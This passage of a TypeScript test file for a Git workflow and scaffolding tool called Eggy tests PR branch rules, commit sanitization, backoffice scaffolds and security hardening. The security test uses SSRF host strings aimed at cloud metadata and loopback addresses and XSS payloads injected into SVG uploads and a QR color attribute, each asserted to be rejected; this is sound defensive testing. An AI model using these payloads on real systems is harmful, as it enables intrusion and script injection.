  const noHotfixStrict = BlueprintsModule.buildEggyGitflowStrictMarkdown({
    repoName: 'demo',
    mainBranch: 'main',
    devBranch: 'dev',
    hotfixBranch: null,
    releaseBranch: 'chore/releases/v*',
  })
  assert.match(noHotfixStrict, /Zero-Garbage-Branch & Worktree Hygiene/)
  assert.match(noHotfixStrict, /Default Release Freeze & Pre-Flight `main -> dev` Sync Gate/)
  assert.match(noHotfixStrict, /`chore\/releases\/\*`, `chore\/dependabot`/)
  assert.doesNotMatch(noHotfixStrict, /hotfix\/v\*/)
  assert.doesNotMatch(noHotfixStrict, /release\/v\*/)

  const autopilot = BlueprintsModule.buildEggyAiAutopilotMarkdown({
    repoName: 'demo',
    mainBranch: 'main',
    devBranch: 'dev',
    hotfixBranch: 'hotfix',
  } as Parameters<typeof BlueprintsModule.buildEggyAiAutopilotMarkdown>[0])
  assert.match(autopilot, /Zero-Garbage-Branch & Worktree Hygiene/)
  assert.match(autopilot, /Strict Default Release Freeze/)
  assert.match(autopilot, /eggy release --resume/)
  assert.match(autopilot, /--cherry-pick <fix-sha>/)
  assert.match(autopilot, /eggy sync --clean/)
  assert.match(autopilot, /fix\/\*`-ONLY/i)
  assert.match(autopilot, /eggy task <non-fix-type>/)
})

test('Strict Eggy SOP: release/* and hotfix/v* accept ONLY non-breaking fix/* PRs (clamped against overrides, forks, and malformed targets)', () => {
  const maliciousMatrix = buildBranchMatrix({
    mainBranch: 'main',
    devBranch: 'dev',
    releaseBranch: 'release/v*',
    hotfixBranch: 'hotfix/v*',
    hotfixAllowedPrefixes: 'fix/,feat/,chore/',
    branchMatrixJson: JSON.stringify({
      'release/v0.2.0': {
        kind: 'integration',
        allowedSources: ['dev'],
        allowedPrefixes: ['feat/', 'chore/', 'fix/'],
        allowedBots: ['dependabot[bot]:dependabot/'],
      },
      'hotfix/v0.2.1': {
        kind: 'hotfix',
        allowedSources: ['dev'],
        allowedPrefixes: ['feat/', 'docs/', 'fix/'],
        allowedBots: ['dependabot[bot]:dependabot/'],
      },
      hotfix: {
        kind: 'hotfix',
        allowedPrefixes: ['feat/', 'fix/'],
      },
    }),
  })

  for (const target of ['release/v0.2.0', 'hotfix/v0.2.1']) {
    const validFix = validatePullRequest({
      prTitle: 'fix: resolve staging crash',
      prBody: 'issues:\n- fix: resolve staging crash (#10)',
      baseRef: target,
      headRef: 'fix/resolve-staging-crash',
      isSameRepo: true,
      linkedIssues: [{ number: 10, title: 'fix: resolve staging crash', state: 'open', isPullRequest: false }],
      branchMatrix: maliciousMatrix,
    })
    assert.equal(validFix.ok, true, `Valid fix/* PR must pass on ${target}`)

    const forkFix = validatePullRequest({
      prTitle: 'fix: fork patch',
      prBody: 'Closes #11',
      baseRef: target,
      headRef: 'fix/fork-patch',
      isSameRepo: false,
      linkedIssues: [{ number: 11, title: 'fix: fork patch', state: 'open', isPullRequest: false }],
      branchMatrix: maliciousMatrix,
    })
    assert.equal(forkFix.ok, false, `Fork PR must be rejected on ${target}`)

    const rejectedCases: Array<[string, string, string?]> = [
      ['feat: new dashboard', 'feat/new-dashboard'],
      ['chore: bump deps', 'chore/bump-deps'],
      ['docs: update guide', 'docs/update-guide'],
      ['refactor: clean code', 'refactor/clean-code'],
      ['fix!: breaking change', 'fix-breaking/breaking-change'],
      ['chore(deps): bump lodash', 'dependabot/npm_and_yarn/lodash-4.17.21', 'Bot'],
    ]
    for (const [title, headRef, authorType] of rejectedCases) {
      const res = validatePullRequest({
        prTitle: title,
        prBody: `issues:\n- ${title} (#12)`,
        baseRef: target,
        headRef,
        isSameRepo: true,
        authorLogin: authorType === 'Bot' ? 'dependabot[bot]' : 'mnrendra',
        authorType: authorType ?? 'User',
        linkedIssues: [{ number: 12, title, state: 'open', isPullRequest: false }],
        branchMatrix: maliciousMatrix,
      })
      assert.equal(res.ok, false, `Non-fix/breaking/bot PR '${headRef}' must be rejected on ${target}`)
    }
  }

  for (const malformedTarget of ['release/foo', 'release/0.2.0', 'hotfix/foo', 'hotfix/0.2.1']) {
    const res = validatePullRequest({
      prTitle: 'fix: valid fix',
      prBody: 'Closes #15',
      baseRef: malformedTarget,
      headRef: 'fix/valid-fix',
      isSameRepo: true,
      linkedIssues: [{ number: 15, title: 'fix: valid fix', state: 'open', isPullRequest: false }],
      branchMatrix: maliciousMatrix,
    })
    assert.equal(res.ok, false, `Malformed target '${malformedTarget}' must be rejected`)
  }

  const defaultCfg = createDefaultUserConfiguration('fullstack')
  assert.deepEqual(defaultCfg.mainAllowedSources, [])
  assert.equal(defaultCfg.devAllowedPrefixes.includes('feat-breaking/'), true)
  const defaultArtifacts = generateAllConfigurationArtifacts(defaultCfg)
  const preCommit = defaultArtifacts.find((f) => f.path === '.githooks/pre-commit')?.content ?? ''
  assert.match(preCommit, /eggyBase/)
  assert.match(preCommit, /eggy task <type>/)
  const preMerge = defaultArtifacts.find((f) => f.path === '.githooks/pre-merge-commit')?.content ?? ''
  assert.match(preMerge, /main/)
  assert.match(preMerge, /release/)
})

test('Tier-3 Zero-Sync-Commit primitives: bot sync PR validation, body sanitization, meta codec, and Web UI canonical header picker', async () => {
  const {
    validatePullRequest,
    sanitizeReplayedCommitBody,
    encodeTier3SyncMetaComment,
    parseTier3SyncMetaComment,
    selectCanonicalWebUiResolvedCommitMessage,
  } = await import('../src/gitops.ts')

  // 1. Eggy stage bots and github-actions[bot] may open same-repo chore/sync-main-* PRs with 1:1 matching Issue
  for (const botLogin of ['eggysh[bot]', 'eggysh-stg[bot]', 'github-actions[bot]']) {
    const res = validatePullRequest({
      prTitle: 'chore: sync main v0.2.0',
      prBody: 'issues:\n- chore: sync main v0.2.0 (#88)',
      baseRef: 'dev',
      headRef: 'chore/sync-main-v0-2-0',
      isSameRepo: true,
      authorLogin: botLogin,
      authorType: 'Bot',
      linkedIssues: [{ number: 88, title: 'chore: sync main v0.2.0', state: 'open', isPullRequest: false }],
    })
    assert.equal(res.ok, true, `${botLogin} should pass on chore/sync-main-v0-2-0: ${res.errors.join('; ')}`)
  }

  // Untrusted bot or fork PR or mismatched Issue title must still be rejected fail-closed
  const untrustedBot = validatePullRequest({
    prTitle: 'chore: sync main v0.2.0',
    prBody: 'issues:\n- chore: sync main v0.2.0 (#88)',
    baseRef: 'dev',
    headRef: 'chore/sync-main-v0-2-0',
    isSameRepo: true,
    authorLogin: 'evil-bot[bot]',
    authorType: 'Bot',
    linkedIssues: [{ number: 88, title: 'chore: sync main v0.2.0', state: 'open', isPullRequest: false }],
  })
  assert.equal(untrustedBot.ok, false)

  const forkBot = validatePullRequest({
    prTitle: 'chore: sync main v0.2.0',
    prBody: 'issues:\n- chore: sync main v0.2.0 (#88)',
    baseRef: 'dev',
    headRef: 'chore/sync-main-v0-2-0',
    isSameRepo: false,
    authorLogin: 'eggysh[bot]',
    authorType: 'Bot',
    linkedIssues: [{ number: 88, title: 'chore: sync main v0.2.0', state: 'open', isPullRequest: false }],
  })
  assert.equal(forkBot.ok, false)

  // 2. sanitizeReplayedCommitBody strips stale Closes # / issues: blocks while keeping subject, prose, BREAKING CHANGE, Co-authored-by
  const rawCommit = [
    'feat: docs ui (#95)',
    '',
    'issues:',
    '- feat: docs ui (#90)',
    '',
    'Closes #90',
    'Fixes #91',
    '',
    'Three-pane Next.js 16 documentation UI.',
    '',
    'BREAKING CHANGE: requires Node 24',
    '',
    'Co-authored-by: Rendra <dev@eggy.example>',
  ].join('\n')
  const sanitized = sanitizeReplayedCommitBody(rawCommit)
  assert.ok(sanitized.startsWith('feat: docs ui (#95)'))
  assert.doesNotMatch(sanitized, /Closes #90|Fixes #91|issues:/i)
  assert.match(sanitized, /Three-pane Next\.js 16 documentation UI\./)
  assert.match(sanitized, /BREAKING CHANGE: requires Node 24/)
  assert.match(sanitized, /Co-authored-by: Rendra <dev@eggy\.example>/)

  // 3. Meta comment codec round-trip & malformed rejection
  const shaA = 'a'.repeat(40)
  const shaB = 'b'.repeat(40)
  const shaC = 'c'.repeat(40)
  const encoded = encodeTier3SyncMetaComment({
    mainSha: shaA,
    prefixTipSha: shaA,
    baseDevSha: shaB,
    conflictCommitSha: shaC,
    tag: 'v0.2.0',
    remainingCommits: [shaC],
  })
  const parsed = parseTier3SyncMetaComment(`Some body\n\n${encoded}\n`)
  assert.deepEqual(parsed, {
    mainSha: shaA,
    prefixTipSha: shaA,
    baseDevSha: shaB,
    conflictCommitSha: shaC,
    tag: 'v0.2.0',
    remainingCommits: [shaC],
  })
  assert.equal(parseTier3SyncMetaComment('<!-- eggy-sync-meta: {"mainSha":"not-a-sha"} -->'), null)

  // 4. Web UI 2-parent merge canonical header picker preserves highest SemVer precedence without chore: sync
  const picked = selectCanonicalWebUiResolvedCommitMessage([
    { sha: shaB, message: 'chore: package metadata (#98)', author: { name: 'Dev', email: 'dev@eggy.example' } },
    { sha: shaC, message: 'feat: docs ui (#95)\n\nCloses #90', author: { name: 'Rendra', email: 'dev@eggy.example' } },
    { sha: shaA, message: 'docs: unify metadata (#100)' },
  ])
  assert.ok(picked.message.startsWith('feat: docs ui (#95)'))
  assert.match(picked.message, /chore: package metadata \(#98\)/)
  assert.match(picked.message, /docs: unify metadata \(#100\)/)
  assert.doesNotMatch(picked.message, /Closes #90/)
  assert.match(picked.message, /Co-authored-by: Rendra <dev@eggy\.example>/)
})

test('security hardening: IPv6/NAT64/localhost SSRF, redis backend preset, PSL WebAuthn, SVG/QR sanitization, and rulesets preview check binding', async () => {
  const { isDisallowedNonLoopbackHost, buildOidcRequestUrl } = await import('../src/oidc-client.ts')
  const { validateBackendConfiguration } = await import('../src/backend-preset.ts')
  const { buildWellKnownWebAuthnPayload, provisionAuthMfaSecrets } = await import(
    '../src/mfa-webauthn.ts'
  )
  const { validateAndSanitizeMarketplaceIconUpload } = await import(
    '../src/presets/preset-catalogs.ts'
  )
  const { renderQrCodeSvg } = await import('../src/qr-svg.ts')

  // 1. Canonical IPv6 / NAT64 / .localhost / wildcard-DNS SSRF blocking
  assert.equal(isDisallowedNonLoopbackHost('[::7f00:1]'), true)
  assert.equal(isDisallowedNonLoopbackHost('[::a9fe:a9fe]'), true)
  assert.equal(isDisallowedNonLoopbackHost('[64:ff9b::a9fe:a9fe]'), true)
  assert.equal(isDisallowedNonLoopbackHost('localhost.'), true)
  assert.equal(isDisallowedNonLoopbackHost('sub.localhost'), true)
  assert.equal(isDisallowedNonLoopbackHost('7f000001.nip.io'), true)
  assert.equal(isDisallowedNonLoopbackHost('api.github.com'), false)
  assert.throws(
    () => buildOidcRequestUrl('https://[::a9fe:a9fe]/token', 'https://api.eggy.sh'),
    /disallowed private or rebinding host/
  )

  // 2. Redis backend configuration parity with @eggysh/cli
  const redisCompat = PresetsModule.getCompatibleBackendDatabaseOptions('redis')
  assert.equal(redisCompat.defaultProvider, 'upstash-redis')
  assert.ok(redisCompat.providers.includes('redis-cloud'))
  assert.ok(redisCompat.orms.includes('upstash-sdk'))
  const redisCfg = validateBackendConfiguration({
    database: 'redis',
    orm: 'upstash-sdk',
    databaseProvider: 'upstash-redis',
  })
  assert.equal(redisCfg.database, 'redis')
  assert.equal(redisCfg.orm, 'upstash-sdk')
  assert.equal(redisCfg.databaseProvider, 'upstash-redis')

  // 3. PSL-aware WebAuthn related origins & RP ID guard
  const doc = buildWellKnownWebAuthnPayload({
    WEBAUTHN_RELATED_ORIGINS: [
      'https://a.example.co.uk',
      'https://b.other.co.uk',
      'https://c.third.co.uk',
      'https://d.fourth.co.uk',
      'https://e.fifth.co.uk',
      'https://f.sixth.co.uk',
    ].join(','),
  })
  assert.equal(doc.origins.length, 5)
  const badPublicSuffix = provisionAuthMfaSecrets({ customDomain: 'co.uk' })
  assert.equal(badPublicSuffix.WEBAUTHN_RP_ID, undefined)

  // 4. SVG entity & active-tag rejection + QR SVG color allowlist
  const entityBypass = validateAndSanitizeMarketplaceIconUpload({
    fileName: 'icon.svg',
    mimeType: 'image/svg+xml',
    contentBase64: Buffer.from(
      '<svg xmlns="http://www.w3.org/2000/svg"><a href="&#106;avascript:alert(1)">x</a></svg>',
      'utf8'
    ).toString('base64'),
  })
  assert.equal(entityBypass.valid, false)
  const useBypass = validateAndSanitizeMarketplaceIconUpload({
    fileName: 'icon.svg',
    mimeType: 'image/svg+xml',
    contentBase64: Buffer.from(
      '<svg xmlns="http://www.w3.org/2000/svg"><use href="#x"/></svg>',
      'utf8'
    ).toString('base64'),
  })
  assert.equal(useBypass.valid, false)
  const qr = renderQrCodeSvg('otpauth://totp/Eggy:user@eggy.example?secret=JBSWY3DPEHPK3PXP', {
    darkColor: '" onload="alert(1)',
    lightColor: '#ffffff',
  })
  assert.doesNotMatch(qr, /onload=/)
  assert.match(qr, /fill="#09090b"/)

  // 5. rulesets.preview.json binds 'test' check to GitHub Actions (15368) in app mode
  const appCfg = {
    ...createDefaultUserConfiguration('fullstack'),
    workflowMode: 'app' as const,
    githubAppId: '6149935',
  }
  const previewArtifacts = generateAllConfigurationArtifacts(appCfg)
  const rulesetsPreview = JSON.parse(
    previewArtifacts.find((f) => f.path === 'rulesets.preview.json')?.content ?? '[]'
  ) as Array<{
    name?: string
    rules?: Array<{
      type?: string
      parameters?: {
        required_status_checks?: Array<{ context?: string; integration_id?: number }>
      }
    }>
  }>
  const devRuleset = rulesetsPreview.find((r) => r.name === 'Eggy dev Protection')
  const statusChecks =
    devRuleset?.rules?.find((r) => r.type === 'required_status_checks')?.parameters
      ?.required_status_checks ?? []
  const testCheck = statusChecks.find((c) => c.context === 'test')
  assert.equal(testCheck?.integration_id, 15368)
})

test('scaffolding specs and verifiers enforce universal scrollability, top-left Brand->Landing, zero sidebar Surfaces menu, and Thin-RSC + Client-Side First architecture', () => {
  const artifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('fullstack'),
    shadcn: createDefaultShadcnConfiguration(),
  })
  const designSystem = artifacts.find((f) => f.path === 'eggy/DESIGN_SYSTEM.md')?.content ?? ''
  const nextJsSpec = artifacts.find((f) => f.path === 'eggy/NEXTJS_BEST_PRACTICES.md')?.content ?? ''
  const uiBlocks =
    artifacts.find((f) => f.path === 'eggy/scaffolding/fullstack-ui-blocks.tsx')?.content ?? ''
  const verifyUi =
    artifacts.find((f) => f.path === 'scripts/verify-design-system.mjs')?.content ?? ''
  const verifyNext =
    artifacts.find((f) => f.path === 'scripts/verify-nextjs-best-practices.mjs')?.content ?? ''

  assert.match(designSystem, /Universal Width & Height Scrollability/)
  assert.match(designSystem, /Top-Left Brand Always Navigates to Landing Page/)
  assert.match(designSystem, /Zero Redundant Sibling-Surface/)
  assert.match(designSystem, /<CardAction>/)
  assert.match(nextJsSpec, /Thin RSC Shell \+ Client-Side First Interactive UI/)
  assert.match(nextJsSpec, /React\.useDeferredValue/)
  assert.match(uiBlocks, /landingHref = "\/"/)
  assert.match(uiBlocks, /<CardAction>/)
  assert.match(verifyUi, /SidebarGroupLabel/)
  assert.match(verifyUi, /label\|table/)
  assert.match(verifyNext, /\["src", "app", "components", "hooks", "lib"\]/)
})

test('generateAllConfigurationArtifacts stamps Eggy copyright (https://eggy.sh) and license on every user-generated file', () => {
  const artifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('fullstack'),
    shadcn: createDefaultShadcnConfiguration(),
  })
  const checkedPaths = [
    '.github/workflows/ci.yml',
    '.githooks/pre-commit',
    'scripts/verify-production-readiness.mjs',
    'eggy/scaffolding/fullstack-ui-blocks.tsx',
    'eggy/GITFLOW_STRICT.md',
  ]
  for (const rel of checkedPaths) {
    const file = artifacts.find((f) => f.path === rel)
    assert.ok(file, `Expected generated artifact '${rel}'`)
    assert.match(file.content, /Copyright \(c\) \d{4} Eggy \(https:\/\/eggy\.sh\)/)
    assert.match(file.content, /License:\s*MIT|@license\s+MIT/)
  }
  const eggyJson = artifacts.find((f) => f.path === '.github/eggy.json')
  assert.ok(eggyJson)
  assert.doesNotThrow(() => JSON.parse(eggyJson.content))
})

test('backoffice SSoT scaffold generates VPN-gated apps/backoffice with Passkey-primary, Google outline, & Email+Password secondary default login', async () => {
  const {
    BACKOFFICE_DEFAULT_LOGIN_METHODS,
    buildBackofficeBlueprintMarkdown,
    buildBackofficeOwnerBootstrapScriptMjs,
    buildBackofficeOwnerSetupLoginUrl,
    buildBackofficeScaffoldingBlocksTsx,
    buildRunnableBackofficeAppFiles,
    generateBackofficeBootstrapPassword,
    parseBackofficeOwnerSetupHash,
  } = await import('../src/blueprints/backoffice-scaffold.ts')

  assert.deepEqual(BACKOFFICE_DEFAULT_LOGIN_METHODS, ['passkey', 'google', 'email-password'])

  const generatedPw = generateBackofficeBootstrapPassword()
  assert.equal(generatedPw.length, 24)
  assert.match(generatedPw, /^[A-HJ-NP-Za-km-z2-9]{24}$/)
  assert.match(generatedPw, /[A-Z]/)
  assert.match(generatedPw, /[a-z]/)
  assert.match(generatedPw, /[2-9]/)
  assert.throws(() => generateBackofficeBootstrapPassword(8))

  const setupUrl = buildBackofficeOwnerSetupLoginUrl(
    'https://backoffice.acme.example/',
    'owner@acme.example',
    generatedPw
  )
  assert.ok(setupUrl.startsWith('https://backoffice.acme.example/login#'))
  assert.equal(setupUrl.includes('?'), false, 'Setup credentials must only live in RFC 3986 #fragment')
  const parsedHash = parseBackofficeOwnerSetupHash(setupUrl.slice(setupUrl.indexOf('#')))
  assert.deepEqual(parsedHash, {
    email: 'owner@acme.example',
    tempPassword: generatedPw,
  })
  assert.equal(parseBackofficeOwnerSetupHash('#email=owner@acme.example&pw=abc'), null)
  assert.equal(parseBackofficeOwnerSetupHash('#bo_setup=1&email=invalid&pw=Abcdefgh1234'), null)
  assert.equal(parseBackofficeOwnerSetupHash('#bo_setup=1&email=owner@acme.example&pw=short'), null)

  const bootstrapScript = buildBackofficeOwnerBootstrapScriptMjs({
    brandName: 'Acme Cloud',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(bootstrapScript, /Acme Cloud Backoffice/)
  assert.match(bootstrapScript, /mustChangePassword: true/)
  assert.match(bootstrapScript, /\.env\.backoffice-owner\.local/)
  assert.match(bootstrapScript, /generateSecurePassword\(24\)/)
  assert.match(bootstrapScript, /user-select:all/)
  assert.match(bootstrapScript, /Copy Password &amp; Auto-Fill Login/)
  assert.match(bootstrapScript, /params\.set\('bo_setup', '1'\)/)
  assert.match(bootstrapScript, /Priority:\s*'urgent'/)
  assert.match(bootstrapScript, /'X-MSMail-Priority':\s*'High'/)
  assert.match(bootstrapScript, /'X-Entity-Ref-ID'/)

  const { buildTotpOtpAuthUri } = await import('../src/mfa-webauthn.ts')
  const totpUri = buildTotpOtpAuthUri({
    secret: 'JBSWY3DPEHPK3PXP',
    accountName: 'ops@eggy.example',
    issuer: 'Eggy Backoffice',
  })
  assert.match(totpUri, /^otpauth:\/\/totp\/Eggy%20Backoffice:ops%40eggy\.example\?/)
  assert.match(totpUri, /issuer=Eggy%20Backoffice/)
  assert.equal(totpUri.includes('+'), false, 'TOTP issuer must use %20 instead of + for Google Authenticator')

  const bpMd = buildBackofficeBlueprintMarkdown({
    brandName: 'Acme Cloud',
    repoName: 'acme-cloud',
    presetCode: 'b44FiwNyC',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(bpMd, /Passkey[\s\S]*variant="default"/)
  assert.match(bpMd, /Google[\s\S]*variant="outline"/)
  assert.match(bpMd, /Email \/ Username \+ Password[\s\S]*variant="secondary"/)
  assert.match(bpMd, /evaluateBackofficeVpnAccess/)
  assert.match(bpMd, /Acme Cloud Backoffice/)
  assert.match(bpMd, /pnpm backoffice:bootstrap-owner/)

  const blocks = buildBackofficeScaffoldingBlocksTsx({ brandName: 'Acme Cloud' })
  assert.match(blocks, /variant="default"[\s\S]{0,350}Sign in with a Passkey/)
  assert.match(blocks, /variant="outline"[\s\S]{0,350}Continue with Google/)
  assert.match(blocks, /type="submit"[\s\S]{0,160}variant="secondary"[\s\S]{0,240}Continue to Backoffice/)

  const files = buildRunnableBackofficeAppFiles({
    repoName: 'acme-cloud',
    brandName: 'Acme Cloud',
    description: 'Acme SaaS',
    prodOrigin: 'https://acme.example',
    backofficeOrigin: 'https://backoffice.acme.example',
    shadcn: createDefaultShadcnConfiguration(),
  })
  const byPath = new Map(files)
  assert.ok(byPath.has('scripts/bootstrap-backoffice-owner.mjs'))
  assert.ok(byPath.has('apps/backoffice/proxy.ts'))
  assert.ok(byPath.has('apps/backoffice/lib/vpn-access.ts'))
  assert.ok(byPath.has('apps/backoffice/lib/owner-onboarding-handoff.ts'))
  assert.ok(byPath.has('apps/backoffice/components/backoffice-login-shell.tsx'))
  assert.ok(byPath.has('apps/backoffice/components/backoffice-console-shell.tsx'))
  assert.ok(byPath.has('apps/backoffice/components/views/users-tab.tsx'))
  assert.ok(byPath.has('apps/backoffice/components/views/security-tab.tsx'))
  assert.ok(byPath.has('apps/backoffice/test/backoffice.test.mjs'))

  const secTsx = byPath.get('apps/backoffice/components/views/security-tab.tsx')!
  const s1 = secTsx.indexOf('Step 1 · Change Generated Initial Password')
  const s2 = secTsx.indexOf('Step 2 · 3-Channel Phone OTP')
  const s3 = secTsx.indexOf('Step 3 · 2FA / MFA Authenticator')
  const s4 = secTsx.indexOf('Step 4 · Setup Passkey')
  assert.ok(s1 > 0 && s2 > s1 && s3 > s2 && s4 > s3)
  assert.match(secTsx, /24-hour Customer Service Window/)
  assert.match(secTsx, /hasSavedRecoveryCodes/)
  assert.match(secTsx, /disabled=\{!hasSavedRecoveryCodes\}/)
  assert.match(secTsx, /I&apos;ve Saved My Backup Codes/)
  assert.match(secTsx, /variant=\{item\.done \? 'secondary' : 'outline'\}/)
  assert.match(secTsx, /variant=\{active \? 'outline' : 'default'\}/)
  assert.match(secTsx, /\/ 4 Complete/)
  assert.match(secTsx, /Active \(\$\{recoveryCodesCount\}\/10 codes\)/)
  assert.match(secTsx, /renderQrCodeSvg/)
  assert.match(secTsx, /passkey-delete/)
  assert.match(secTsx, /Registered/)
  assert.equal(secTsx.includes('ch.toUpperCase()'), false)
  assert.equal(bootstrapScript.includes('text-transform:uppercase'), false)

  const loginTsx = byPath.get('apps/backoffice/components/backoffice-login-shell.tsx')!
  assert.match(loginTsx, /const anyAuthBusy = submitting \|\| passkeySubmitting \|\| oauthRedirecting/)
  assert.match(loginTsx, /const anyMfaBusy = submitting \|\| passkeySubmitting \|\| sendingPhoneOtp/)
  assert.equal(loginTsx.includes('channel.toUpperCase()'), false)
  const pkIdx = loginTsx.indexOf('Sign in with a Passkey')
  const gIdx = loginTsx.indexOf('Continue with Google')
  const pwIdx = loginTsx.indexOf('Continue to Backoffice')
  assert.ok(pkIdx > 0 && gIdx > pkIdx && pwIdx > gIdx)
  assert.match(loginTsx, /variant="default"[\s\S]{0,350}Sign in with a Passkey/)
  assert.match(loginTsx, /variant="outline"[\s\S]{0,350}Continue with Google/)
  assert.match(loginTsx, /type="submit"[\s\S]{0,160}variant="secondary"[\s\S]{0,240}Continue to Backoffice/)

  const layoutTsx = byPath.get('apps/backoffice/app/layout.tsx')!
  assert.equal((layoutTsx.match(/has-data-\[variant=inset\]:bg-sidebar/g) ?? []).length, 2)

  const consoleTsx = byPath.get('apps/backoffice/components/backoffice-console-shell.tsx')!
  assert.equal(
    consoleTsx.includes("{ id: 'security', label: 'Account Security'"),
    false,
    'Scaffolded Backoffice left sidebar NAV_ITEMS must not duplicate Account Security'
  )
  assert.match(consoleTsx, /activeTab === 'security'\s*\?\s*'Account Security'/)
  assert.match(consoleTsx, /resolvedAvatarUrl/)
  assert.match(consoleTsx, /<SidebarFooter[\s\S]*Account Security/)
  assert.match(consoleTsx, /<SidebarFooter[\s\S]*<img[\s\S]*src=\{resolvedAvatarUrl\}/)
  assert.ok(byPath.has('apps/backoffice/components/views/staff-tab.tsx'))
  assert.ok(byPath.has('apps/backoffice/components/views/emails-tab.tsx'))
  assert.ok(byPath.has('apps/backoffice/components/views/alerts-tab.tsx'))
  assert.match(consoleTsx, /id: 'staff', label: 'Staff & Access'/)
  assert.match(consoleTsx, /id: 'emails', label: 'Emails & Resend'/)
  assert.match(consoleTsx, /id: 'alerts', label: '3rd-Party Alerts'/)

  for (const [rel, content] of files) {
    if (rel.endsWith('.tsx')) {
      assert.doesNotMatch(
        content,
        /<(button|input|select|textarea|label|table)(?=[\s/>])/,
        `Scaffolded ${rel} must not use raw HTML controls`
      )
      assert.doesNotMatch(
        content,
        /<SidebarGroupLabel[^>]*>\s*(?:Surfaces|Ecosystem)\s*<\/SidebarGroupLabel>/,
        `Scaffolded ${rel} must not render redundant Surfaces/Ecosystem group`
      )
    }
  }
})

test('Eggy 5 Strict Mandatory Task Rules: SSoT checklist builder, idempotency, overflow guard, & scaffolded .md specs', async () => {
  assert.equal(EGGY_MANDATORY_TASK_RULES.length, 5)
  assert.deepEqual(
    EGGY_MANDATORY_TASK_RULES.map((r) => r.id),
    [
      'unit-and-layered-tests-authored',
      'readme-synchronized',
      'all-test-suites-executed',
      'code-lint-executed',
      'security-check-executed',
    ]
  )

  const checklist = buildEggyTaskMandatoryChecklistMarkdown({
    taskType: 'feat',
    branchName: 'feat/add-webhooks',
    baseBranch: 'dev',
  })
  assert.ok(checklist.startsWith(EGGY_TASK_DOD_MARKER))
  assert.match(checklist, /unit tests/i)
  assert.match(checklist, /integration tests/i)
  assert.match(checklist, /component tests/i)
  assert.match(checklist, /E2E tests/i)
  assert.match(checklist, /README\.md/)
  assert.match(checklist, /eslint/i)
  assert.match(checklist, /security checks/i)
  assert.match(checklist, /`feat\/add-webhooks`/)

  // Empty description produces the checklist directly
  const fromEmpty = ensureEggyTaskIssueBodyWithMandatoryChecklist('', {
    taskType: 'feat',
    branchName: 'feat/empty-desc',
    baseBranch: 'dev',
  })
  assert.ok(fromEmpty.startsWith(EGGY_TASK_DOD_MARKER))

  // Custom description is preserved above the checklist, and re-running is strictly idempotent
  const withDesc = ensureEggyTaskIssueBodyWithMandatoryChecklist('Implement OAuth PKCE flow.', {
    taskType: 'feat',
    branchName: 'feat/oauth-pkce',
    baseBranch: 'dev',
  })
  assert.ok(withDesc.startsWith('Implement OAuth PKCE flow.\n\n<!-- eggy-task-dod: v1 -->'))
  assert.equal(ensureEggyTaskIssueBodyWithMandatoryChecklist(withDesc), withDesc)

  // Overflow protection never exceeds GitHub's 65,536-character Issue body limit
  const hugeDesc = 'x'.repeat(65_500)
  assert.equal(ensureEggyTaskIssueBodyWithMandatoryChecklist(hugeDesc), hugeDesc)

  // Scaffolded user .md files (`eggy/README.md`, `eggy/GITFLOW_STRICT.md`, `eggy/AI_AUTOPILOT.md`, `AGENTS.md`, `.github/copilot-instructions.md`) carry all 5 rules
  const cfg = {
    ...createDefaultUserConfiguration('fullstack'),
    owner: 'acme',
    repoName: 'demo-app',
  }
  const artifacts = generateAllConfigurationArtifacts(cfg)
  for (const rel of [
    'eggy/README.md',
    'eggy/GITFLOW_STRICT.md',
    'eggy/AI_AUTOPILOT.md',
    'AGENTS.md',
    '.github/copilot-instructions.md',
  ]) {
    const doc = artifacts.find((f) => f.path === rel)
    assert.ok(doc, `Expected generated markdown artifact '${rel}'`)
    assert.match(doc.content, /unit/i, `${rel} must mention unit tests`)
    assert.match(doc.content, /integration/i, `${rel} must mention integration tests`)
    assert.match(doc.content, /component/i, `${rel} must mention component tests`)
    assert.match(doc.content, /E2E/i, `${rel} must mention E2E tests`)
    assert.match(doc.content, /README\.md/, `${rel} must mention README.md updates`)
    assert.match(doc.content, /eslint/i, `${rel} must mention ESLint default lint check`)
    assert.match(doc.content, /security/i, `${rel} must mention security checks`)
  }

  const standaloneGitflow = buildEggyGitflowStrictMarkdown({
    repoName: 'demo-app',
    mainBranch: 'main',
    devBranch: 'dev',
    hotfixBranch: 'hotfix/v*',
  })
  assert.match(standaloneGitflow, /5 (?:Smart Engineering & Security|Strict Mandatory (?:Eggy )?Task) Rules/i)
  const standaloneAutopilot = buildEggyAiAutopilotMarkdown({
    repoName: 'demo-app',
    owner: 'acme',
    mainBranch: 'main',
    devBranch: 'dev',
    projectType: 'fullstack',
    hasShadcn: true,
    hasNextJs: true,
    hasBackend: true,
    auth: cfg.auth!,
    email: cfg.email!,
    monitoring: cfg.monitoring!,
    stack: cfg.stack!,
  })
  assert.match(standaloneAutopilot, /pnpm lint/)
  assert.match(standaloneAutopilot, /5 (?:Smart Engineering & Security|Strict Mandatory Task) Rules/i)
  const standaloneReadme = buildEggyDirectoryReadme({
    repoName: 'demo-app',
    owner: 'acme',
    mainBranch: 'main',
    devBranch: 'dev',
    projectType: 'fullstack',
    hasShadcn: true,
    hasNextJs: true,
    hasBackend: true,
    auth: cfg.auth!,
    email: cfg.email!,
    monitoring: cfg.monitoring!,
    stack: cfg.stack!,
  })
  assert.match(standaloneReadme, /5 (?:Smart Engineering & Security|Strict Mandatory Task) Rules/i)

  const claudeMd = artifacts.find((f) => f.path === 'CLAUDE.md')?.content ?? ''
  const geminiMd = artifacts.find((f) => f.path === 'GEMINI.md')?.content ?? ''
  const prePushHook = artifacts.find((f) => f.path === '.githooks/pre-push')?.content ?? ''
  assert.equal(claudeMd.includes('@eggy/'), false)
  assert.equal(geminiMd.includes('@eggy/'), false)
  assert.match(prePushHook, /refs\/tags\/v\[0-9\]\*\.\[0-9\]\*\|refs\/tags\/v\[0-9\]\*\)/)
  const { spawnSync } = await import('node:child_process')
  const floatTagRes = spawnSync('/bin/sh', ['-c', prePushHook], {
    input: 'refs/tags/v0 1111111111111111111111111111111111111111 refs/tags/v0 0000000000000000000000000000000000000000\n',
    encoding: 'utf8',
  })
  assert.equal(floatTagRes.status, 1)
  const workBranchRes = spawnSync('/bin/sh', ['-c', prePushHook], {
